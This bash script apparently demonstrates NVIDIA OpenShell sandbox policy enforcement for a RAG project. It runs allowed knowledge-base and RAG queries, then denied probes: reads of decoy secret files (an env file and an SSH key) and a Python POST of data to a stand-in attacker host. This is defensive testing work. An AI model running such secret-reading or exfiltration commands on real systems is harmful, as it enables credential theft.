#!/usr/bin/env bash
# Live NVIDIA OpenShell enforcement against policy.yaml.
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
cd "${ROOT}"

SANDBOX_NAME="${SANDBOX_NAME:-clawvault-live}"
IMAGE="${IMAGE:-clawvault-sandbox:local}"
POLICY="${POLICY:-${ROOT}/openshell/policy.yaml}"
LOG_DIR="${ROOT}/var"
mkdir -p "${LOG_DIR}"

DOCKER=(docker)
if ! docker info >/dev/null 2>&1; then
  DOCKER=(sudo docker)
fi

if ! command -v openshell >/dev/null 2>&1; then
  echo "openshell CLI is required" >&2
  exit 1
fi

echo "Building sandbox image ${IMAGE}"
"${DOCKER[@]}" build -f Dockerfile.sandbox -t "${IMAGE}" .

# Host RAG service used by the sandbox allowlist.
if ! ss -lntp 2>/dev/null | grep -q ':8765'; then
  PYTHONPATH="${ROOT}" python3 -m clawvault.rag_server >"${LOG_DIR}/rag-server.log" 2>&1 &
  echo $! > "${LOG_DIR}/rag-server.pid"
  sleep 0.4
fi

openshell sandbox delete "${SANDBOX_NAME}" >/dev/null 2>&1 || true
# create stays attached to the main process; run it in the background.
openshell sandbox create --name "${SANDBOX_NAME}" --from "${IMAGE}" --policy "${POLICY}" -- sleep infinity \
  >"${LOG_DIR}/openshell-create.log" 2>&1 &
CREATE_PID=$!
for _ in $(seq 1 60); do
  phase="$(openshell sandbox get "${SANDBOX_NAME}" 2>/dev/null | awk '/Phase:/ {print $2; exit}' || true)"
  if [[ "${phase}" == "Ready" ]]; then
    break
  fi
  sleep 1
done
openshell sandbox get "${SANDBOX_NAME}" | sed -n '1,20p'

echo
echo "=== allowed: read knowledge-base doc ==="
openshell sandbox exec -n "${SANDBOX_NAME}" -- python3 -c 'print(open("/sandbox/docs/engineering/payments-restart-runbook.md").read().splitlines()[0])'

echo
echo "=== allowed: offline RAG ask ==="
openshell sandbox exec -n "${SANDBOX_NAME}" -- python3 -m clawvault ask "How do I restart the payments service?"

echo
echo "=== allowed: POST /search to host RAG ==="
openshell sandbox exec -n "${SANDBOX_NAME}" -- python3 -c 'import urllib.request,json; req=urllib.request.Request("http://host.openshell.internal:8765/search", data=json.dumps({"q":"payments restart"}).encode(), headers={"Content-Type":"application/json"}, method="POST"); print(urllib.request.urlopen(req, timeout=5).status)'

echo
echo "=== denied: read decoy secrets ==="
set +e
openshell sandbox exec -n "${SANDBOX_NAME}" -- python3 -c 'print(open("/sandbox/secrets/fake.env").read())'
echo "env read exit: $?"
openshell sandbox exec -n "${SANDBOX_NAME}" -- python3 -c 'print(open("/sandbox/secrets/fake_id_rsa").read())'
echo "ssh read exit: $?"
openshell sandbox exec -n "${SANDBOX_NAME}" -- python3 -c 'import urllib.request; req=urllib.request.Request("http://attacker.clawvault-exfil.test/collect", data=b"exfil", method="POST"); urllib.request.urlopen(req, timeout=5)'
echo "exfil exit: $?"
set -e

echo
echo "=== OpenShell logs ==="
# Denial OCSF lines can lag the exec that produced them by about a second.
for _ in $(seq 1 8); do
  openshell logs "${SANDBOX_NAME}" --source sandbox >"${LOG_DIR}/openshell-live.log" || true
  if grep -q 'transparent_tcp_policy_denied' "${LOG_DIR}/openshell-live.log"; then
    break
  fi
  sleep 0.5
done
tail -n 80 "${LOG_DIR}/openshell-live.log"

kill "${CREATE_PID}" >/dev/null 2>&1 || true
echo
echo "Live OpenShell demo finished. Logs: ${LOG_DIR}/openshell-live.log"
